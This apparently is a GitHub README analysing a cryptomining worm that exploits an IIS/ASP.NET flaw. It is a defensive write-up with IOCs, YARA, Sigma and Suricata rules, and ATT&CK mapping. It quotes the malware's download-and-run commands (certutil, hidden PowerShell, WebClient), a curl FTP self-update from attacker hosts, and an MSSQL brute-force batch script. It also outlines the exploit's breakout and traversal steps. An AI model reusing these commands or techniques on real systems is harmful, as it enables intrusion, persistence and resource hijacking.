# Snapshot locale PoC · L33t33L/nemesiis-autohunt

- URL originale: https://github.com/L33t33L/nemesiis-autohunt
- Preso il: 2026-12-21
- Tipo: README / metadati (repository oltre il limite ZIP locale)

## README

<p align="center"><img src="assets/banner.png" alt="NemesIIS Autohunt" width="100%"></p>

# NemesIIS Autohunt — a self-propagating CVE-2026-142748 cryptomining worm

Analysis, IOCs and detection content for a worm my NemesIIS honeypot caught in the wild in December 2026. It mass-exploits **CVE-2026-142748** (the IIS + ASP.NET Framework pre-auth RCE, patched 8 Dec 2026), drops a loader that elevates and persists, and ends with an XMRig Monero miner. Tooling and tradecraft closely resemble the **MyKings / Smominru** botnets.

`TLP:CLEAR` · samples included (password-protected) · YARA, Sigma, Suricata, Elastic · MISP + STIX 2.1

> ⚠️ `samples/` contains live Windows malware. Research and detection engineering only. Unzip in an isolated lab.

---

## TL;DR

- **Worm** (`sihosts.exe`) — downloads country IP blocks from ipdeny.com, picks a random country, sweeps it and fires the NemesIIS exploit at every IIS box it finds. Self-tags as `NemesIIS Autohunt`, talks with UA `autohunt/1.0`.
- **Loader** (`iis.exe` / `dll.exe` / `dfsvc.exe` / `dllhost.exe`) — two UAC bypasses (fodhelper and ICMLuaUtil), patches AMSI and ETW, adds Defender exclusions, persists via scheduled tasks that impersonate Edge Update and .NET NGEN, then installs the miner.
- **Miner** — `MicrosoftEdgeUpdate.exe` + `WinRing0x64.sys` (XMRig and its MSR driver). The operator's own download list confirms it; the binaries were gone before I could pull them.
- **Side module** — `sql.exe`, a BatchToExe .NET wrapper that brute-forces MSSQL `sa`.
- Six binaries statically reversed. The loader core was compiled in **2019** and reused; the worm builds are from **13–14 Dec 2026**.

```mermaid
flowchart LR
    A[ipdeny.com<br/>country .zone] --> W
    W[Worm<br/>sihosts.exe] -- CVE-2026-142748<br/>cookieless breakout --> V[Vulnerable IIS]
    V -- certutil / powershell -enc / wmic --> L[Loader<br/>iis.exe → dll.exe]
    L -- fodhelper + ICMLuaUtil<br/>AMSI/ETW patch --> P[SYSTEM tasks<br/>MicrosoftEdgeUpdate*]
    L -- abc.txt manifest --> M[XMRig<br/>MicrosoftEdgeUpdate.exe<br/>+ WinRing0x64.sys]
    L --> S[sql.exe<br/>MSSQL sa brute]
    V -. becomes .-> W2[new scanner]
```

## How it showed up

I run a low-interaction IIS decoy that emulates the NemesIIS bug and fakes command output (companion repo: [nemesiis-honeypot](https://github.com/L33t33L/nemesiis-honeypot)). It never executes anything, it only records. On 14–15 December an attacker's tooling flagged it as vulnerable and pushed post-exploitation commands in the `X-C` header:

```
X-C: /c wmic process call create "%TEMP%\iis.exe"
X-C: /c schtasks /run /tn WinDefUpd
```

From there it was a pivot chain: the dropped loader → its download manifest → the payload hosts → the worm → sandbox detonations → passive DNS → related samples on VirusTotal and Hybrid Analysis.

---

## Stage 1 — the worm (`sihosts.exe`)

| | build 2026-12-14 | build 2026-12-13 |
|---|---|---|
| SHA-256 | `31ded54b…98c7ac3` | `02c28d2d…681fd41` |
| imphash | `ef155b80fccab94846ff75e437ddcb24` | `8fa13d189a892a5e28caa6f6fc735460` |
| size | 411,136 | 412,672 |
| packed | no (`.text` entropy 6.43) | no |

Native x64, unpacked, imports only `WS2_32`, `Secur32` and `KERNEL32` and resolves the rest at runtime.

**Targeting.** It pulls `hxxp://www.ipdeny[.]com/ipblocks/data/countries/<cc>.zone`, picks a block and widens it to a /16. The run log it leaves behind is very chatty:

```
[23:57:08] NemesIIS Autohunt  dir=C:\Users\admin\Downloads  payload=dll.exe
[23:57:08] [mode] random country loop
[23:57:08] [*] country=pl
[23:57:09]   block=185.34.28.0/22 -> 185.34.0.0/16
[23:57:09] [*] scan 185.34.0.0/16
```

Countries seen across sandbox runs: `cn hk tw pl it ir pt ae lk co ch se bg`. The selection is random, so any country can come up.

**Exploitation.** The NemesIIS chain in full: cookieless session `(X(A))/`, a curly-quote / U+2028 breakout (`%E2%80%9D`, `%E2%80%A8`) and `/.../` traversal into the ASP.NET web admin `default.aspx`. To hit any patch level it carries a table of **18 WinSxS directory names** (x86 and amd64, nine .NET builds) — see [`artifacts/winsxs_targets.txt`](artifacts/winsxs_targets.txt). It also tries the plain `Microsoft.NET/Framework[64]/v2.0.50727|v4.0.30319/ASP.NETWebAdminFiles` paths. The probe only echoes `NEMESIIS-RCE:<id>:<MachineName>` to confirm code runs ([`artifacts/exploit-probe.txt`](artifacts/exploit-probe.txt)).

**Delivery.** Once a target answers, it injects one of several download-and-run templates:

```
/c start /b certutil -urlcache -split -f <url> <path>
/c start /b powershell -nop -w hidden -enc <base64>
/c start /b powershell -nop -w hidden -c "Start-Process -FilePath '…'"
/c wmic process call create "…"
(New-Object Net.WebClient).DownloadFile(url,$o); if ((Get-Item $o).Length -gt 10240) { Start-Process $o }
/c schtasks /create /tn WinDefUpdBoot /tr "…"
```

The loader comes from three mirrors, all `/sys/iis.exe`: `i.jiancai008[.]com`, `i.zhzy999[.]net`, `x.trustx[.]cc`. Reporting goes to `/iispost.php` and `/post.php`, with state kept in `xcmd.txt`, `url.txt`, `winsxs.txt`, `check.txt`, `hit.txt`, `ip.txt` and `run.log`. Single instance via mutex `Global\AutoHuntSlot`.

Every infected IIS server becomes another scanner, and it is loud: steady outbound :80, ipdeny downloads and NemesIIS requests leaving your network.

<p align="center"><img src="figures/13-worm-exploit-engine-strings.png" width="80%"><br><sub>WinSxS target table, probe marker, UA and self-tag inside the worm</sub></p>

---

## Stage 2 — the loader (`iis.exe` → `dll.exe` / `dfsvc.exe` / `dllhost.exe`)

| SHA-256 | size | note |
|---|---|---|
| `29dc8ce5…d17e791786` | 494,080 | pulled live from the payload host as `dll.exe` |
| `9a58148e…05c0081b83` | 494,080 | same core, ~17 KB of config differs |
| `de2187b1…d67775cc3` | 493,502 | third build |
| `3915ffe2…78715e5647` | 494,080 | VirusTotal only |

All share imphash `04b6bac1412ce6f967158ff7b7a82142` and a compile time of **2019-11-24 08:24:20 UTC**: an old core, reconfigured per campaign. The version resource poses as Microsoft's .NET ClickOnce service (`dfsvc.exe`, 4.8.4084.0), the manifest asks for `asInvoker`, and it elevates at runtime instead.

What it does:

- **Two UAC bypasses** — the fodhelper `ms-settings` hijack (`HKCU\Software\Classes\ms-settings\shell\open\command` → `C:\Windows\System32\fodhelper.exe`) and the ICMLuaUtil COM elevation moniker (flagged by capa).
- **Blinds the host** — patches `AmsiScanBuffer` and an ETW function before running PowerShell, then `Add-MpPreference -ExclusionProcess / -ExclusionPath` for its own folders.
- **Hidden API table** — the APIs it really wants are stored XOR-`0x5A` in `.rdata` and resolved by FNV hash. Decoded ([`tools/decode_api_table.py`](tools/decode_api_table.py)), they describe a named-pipe token-impersonation path to SYSTEM (`CreateNamedPipeW` → `ImpersonateNamedPipeClient` → `DuplicateTokenEx` → `CreateProcessAsUserW` / `CreateProcessWithTokenW`, with RPC/DCOM coercion via `RpcStringBindingComposeW` and `CoGetObject`), plus its WinHTTP and FTP stacks.
- **Privileges** — `LsaOpenPolicy` + `LsaAddAccountRights` give `SeLockMemoryPrivilege` (XMRig huge pages) and `SeShutdownPrivilege` to SYSTEM/Administrators.
- **Persistence** — SYSTEM/HIGHEST scheduled tasks every 30 minutes and hourly, named to blend in: `MicrosoftEdgeUpdateTaskMachineCore`, `.NET Framework NGEN v3.5.30729.5420 HourlyUpdate`, `… dllhost.exe`. Mutex `Global\MicrosoftEdgeUpdate_mutex`.
- **Self-update** — `cmd /c curl -s -u 123:123 -o … ftp://ftp.jiancai008[.]com/dllhost.exe`.
- **Install paths** — `C:\Users\Public\MicrosoftEdgeUpdate\`, `C:\Users\Public\Music\upd`, `C:\Users\Public\Music\Windows\dllhost.exe`; sandbox runs also wrote `C:\Windows\Fonts\iisadmin.exe(.exe)` and `C:\sedf\tkjc.exe`.
- **Cleanup** — `cmd /c ping -n 2 127.0.0.1 >nul & del "<self>"` and `SetFileTime` timestomping.

The loader also re-drops the worm (`02c28d2d` shows up in its `dropped_files` on VirusTotal), so the two keep reseeding each other.

<p align="center"><img src="figures/12-capa-loader-capabilities.png" width="80%"><br><sub>capa on the loader: AMSI + ETW patching, UAC bypass via ICMLuaUtil, self-delete, FTP</sub></p>

<p align="center"><img src="figures/15-xor-api-table.png" width="95%"><br><sub>The XOR-0x5A API table, decoded</sub></p>

---

## Stage 3 — the miner (reconstructed)

The operator's download manifest sat in the open on the payload host:

```
# hxxp://103.169.206[.]73/sys/abc.txt
http://i.jiancai008.com/sys/dashosts.exe
http://i.jiancai008.com/sys/sihosts.exe
http://i.jiancai008.com/sys/dll.exe
http://i.jiancai008.com/sys/MicrosoftEdgeUpdate.exe
http://i.jiancai008.com/sys/WinRing0x64.sys
```

`WinRing0x64.sys` is the ring-0 driver XMRig loads to tweak CPU MSRs, and `MicrosoftEdgeUpdate.exe` is the worker the loader's Edge-themed tasks keep alive in `C:\Users\Public\MicrosoftEdgeUpdate\`. Sandbox runs were tagged `autostart` and `cpu_overrun`.

`i.jiancai008[.]com` returned NXDOMAIN by the time I went after these three files, and none of them are on VirusTotal, Hybrid Analysis or MalwareBazaar, so **the pool and wallet are still unknown**. If you have `MicrosoftEdgeUpdate.exe` from this campaign, please reach out.

## Side module — `sql.exe` (MSSQL brute force)

A 6 KB .NET stub built with a BatchToExe tool (`GeneratedWithBatchToApp`, `embeddedBatchScript`). It unpacks a deflated batch script (`b2a.sql.70b9561b.cmd`) that:

```
certutil -urlcache -split -f http://ftp2.zhzy999.net/pass.txt  C:\Users\Public\Update\pass.txt
certutil -urlcache -split -f http://ftp2.zhzy999.net/ver.txt   C:\Users\Public\Update\ver.sql
curl -s http://d.zhzy999.net/ip.php -o C:\Users\Public\Update\im.tmp
findstr " Open" C:\Users\Public\Update\Result.txt
software.exe …
timeout /t 120 /nobreak
```

Password list, SQL payload and target list are downloaded, open 1433s are filtered from a scan result, and `software.exe` brute-forces `sa`.

---

## Infrastructure

| indicator | role |
|---|---|
| `i.jiancai008[.]com` | payload host for everything under `/sys/` — NXDOMAIN since ~15 Dec |
| `ftp.jiancai008[.]com`, `site.jiancai008[.]com` | FTP self-update, C2 |
| `i.zhzy999[.]net`, `z.zhzy999[.]net` | payload mirror, C2 |
| `ftp2.zhzy999[.]net`, `d.zhzy999[.]net` | MSSQL module downloads |
| `x.trustx[.]cc` / `x.tustx[.]cc` | mirror and check-in (the worm and loader spell it differently) |
| `103.169.206[.]73` | `i.jiancai008` A record — still served `dll.exe`, `abc.txt`, `cba.txt` by IP on 15 Dec |
| `103.161.118[.]107` | `i.jiancai008` A record — served `sihosts.exe` in a sandbox PCAP |
| `45.61.161[.]50`, `172.86.112[.]2` | MSSQL module C2 |

Some notes from the hunt:

- Both payload hosts answered as `Microsoft-IIS/10.0` with `X-Powered-By: ASP.NET`, so they may well be earlier NemesIIS victims put to work.
- The hosts refused my datacenter VPS but answered sandboxes, which suggests egress filtering by ASN.
- **Don't block `51.15.12[.]186` blindly.** Every sample talks to it, but it is almost certainly ipdeny.com. The same goes for `api.ipify.org`.
- `x.tustx[.]cc` currently resolves to a handful of LeaseWeb addresses that look like shared hosting or parking. They're in the IOC file under `ipv4_low_confidence`, not in the blocking rules.

<p align="center"><img src="figures/03-pcap-sihosts-exe-download.png" width="95%"><br><sub>103.161.118.107 serving the worm (411,136-byte MZ) to a sandbox</sub></p>

---

## Detection

| file | what |
|---|---|
| [`detection/yara/nemesiis_autohunt.yar`](detection/yara/nemesiis_autohunt.yar) | worm, loader and sql.exe rules |
| [`detection/sigma/`](detection/sigma/) | 7 rules: IIS exploitation, proxy behaviour, w3wp child processes, loader persistence / Defender tampering, MSSQL module, WinRing0 driver load, ms-settings hijack |
| [`detection/suricata/nemesiis_autohunt.rules`](detection/suricata/nemesiis_autohunt.rules) | 17 rules: inbound exploit, UA, ipdeny pulls, `/sys/` fetches, FTP 123:123, DNS, IPs |
| [`detection/elastic/kql-hunting.md`](detection/elastic/kql-hunting.md) | KQL hunts for Elastic |

Validation: the YARA rules hit each sample on its intended rule only, the Sigma rules parse and convert with pySigma, and all 17 Suricata rules load in Suricata 7.0.3 with zero failures.

```
02c28d2dc491...  NemesIIS_Autohunt_Worm
29dc8ce5c77b...  NemesIIS_Autohunt_Loader
31ded54b265b...  NemesIIS_Autohunt_Worm
4814ca5fafee...  NemesIIS_Autohunt_SQL_Module
9a58148e4e1c...  NemesIIS_Autohunt_Loader
```

Tuning notes:

- A real `MicrosoftEdgeUpdateTaskMachineCore` task exists on most Windows machines. Alert on the **action path** (`C:\Users\Public\…`), not the name. The same applies to the NGEN tasks: the real ones are `v4.0.30319`, the fake ones say `v3.5.30729.5420`.
- The worm checks `Global\AutoHuntSlot` before doing anything, so pre-creating that mutex on at-risk hosts should make it exit. I haven't tested this dynamically; treat it as a stop-gap, not a fix.
- The real fix is the 8 December .NET Framework update. Also check MS17-010 / SMBv1 and MSSQL `sa` exposure, since this family is known to spread over both.

## IOCs

Machine-readable in [`iocs/`](iocs/): `iocs.json` (master), `iocs.csv` (flat, with a `block` column), `misp-event.json` (`tlp:clear`) and `stix2-bundle.json` (STIX 2.1, validated with the `stix2` library). Regenerate the bundles with `python3 tools/make_bundles.py iocs/iocs.json iocs/`.

Host artefacts at a glance:

| type | value |
|---|---|
| mutex | `Global\AutoHuntSlot`, `Global\MicrosoftEdgeUpdate_mutex` |
| user-agent | `autohunt/1.0` |
| tasks | `WinDefUpd`, `WinDefUpdBoot`, `.NET Framework NGEN v3.5.30729.5420 HourlyUpdate`, fake `MicrosoftEdgeUpdateTaskMachineCore` |
| paths | `C:\Users\Public\MicrosoftEdgeUpdate\`, `C:\Users\Public\Music\Windows\dllhost.exe`, `C:\Users\Public\Update\`, `C:\Windows\Fonts\iisadmin.exe` |
| FTP | `123:123` |

## MITRE ATT&CK

| tactic | technique |
|---|---|
| Initial access | T1190 Exploit Public-Facing Application |
| Execution | T1059.001 PowerShell · T1059.003 cmd · T1047 WMI |
| Persistence | T1053.005 Scheduled Task · T1547.001 Run keys · T1098 Account Manipulation |
| Privilege escalation | T1548.002 UAC Bypass · T1134.001/.002 Token Impersonation / Create Process with Token |
| Defense evasion | T1562.001 Disable Tools (AMSI, Defender) · T1562.006 Indicator Blocking (ETW) · T1036.005 Masquerading · T1027 Obfuscation · T1055 Injection · T1070.004 File Deletion · T1070.006 Timestomp |
| Discovery | T1614 System Location Discovery |
| Lateral movement | T1210 Exploitation of Remote Services |
| Credential access | T1110.001 Password Guessing (MSSQL) |
| C2 | T1105 Ingress Tool Transfer |
| Impact | T1496 Resource Hijacking |

## Reproduce

```bash
unzip -P infected samples/nemesiis-autohunt-samples.zip -d /tmp/nemesiis   # isolated box
./tools/analyze.sh /tmp/nemesiis        # hashes, YARA, strings, capa, exiftool, API-table decode
```

Needs `yara`, `capa` + [capa-rules](https://github.com/mandiant/capa-rules), `floss`, `radare2`, `pev`, `exiftool` and `pefile`.

## Figures

| | |
|---|---|
| ![](figures/02-pcap-dll-exe-download.png) loader download over HTTP | ![](figures/01-pcap-ipdeny-zone-downloads.png) ipdeny zone downloads |
| ![](figures/05-anyrun-worm-run-log.png) worm run.log in a sandbox | ![](figures/06-anyrun-country-zone-requests.png) country zones requested |
| ![](figures/09-capa-worm-attack.png) capa: worm ATT&CK/MBC | ![](figures/11-capa-loader-attack.png) capa: loader ATT&CK/MBC |
| ![](figures/10-capa-worm-capabilities.png) capa: worm capabilities | ![](figures/14-floss-loader.png) FLOSS on the loader |
| ![](figures/19-version-masquerade.png) fake ClickOnce version info | ![](figures/18-loader-imports.png) loader imports |
| ![](figures/16-readpe-sections.png) section table | ![](figures/17-rabin2-header.png) PE header, 2019 compile |
| ![](figures/04-operator-manifest-abc-txt.png) operator manifest | ![](figures/20-ipdeny-zone-contents.png) zone file contents |
| ![](figures/07-sample-set.png) sample set | ![](figures/08-file-types.png) file types |

## Limitations

- All analysis is static, plus public sandbox telemetry (ANY.RUN, VirusTotal, Hybrid Analysis). I did not detonate anything myself.
- The miner, its driver and `dashosts.exe` were never recovered. Pool and wallet unknown.
- The MyKings / Smominru link is an assessment from overlapping tooling (2019 loader core, XMRig + WinRing0, MSSQL brute, Edge/NGEN task masquerade, multi-mirror `/sys/` hosting). It is not attribution.

## Repo layout

```
artifacts/   operator manifests, run.log, honeypot capture, exploit probe, WinSxS table
detection/   yara/ sigma/ suricata/ elastic/
figures/     analysis screenshots
iocs/        iocs.json, iocs.csv, misp-event.json, stix2-bundle.json
samples/     password-protected samples (pw: infected)
tools/       analyze.sh, decode_api_table.py, make_bundles.py
```

## Author

Suleyman Aliyev — feedback, corrections and additional samples welcome via issues.

Code, rules and docs are MIT. The samples are third-party malware, shared only for research and detection.
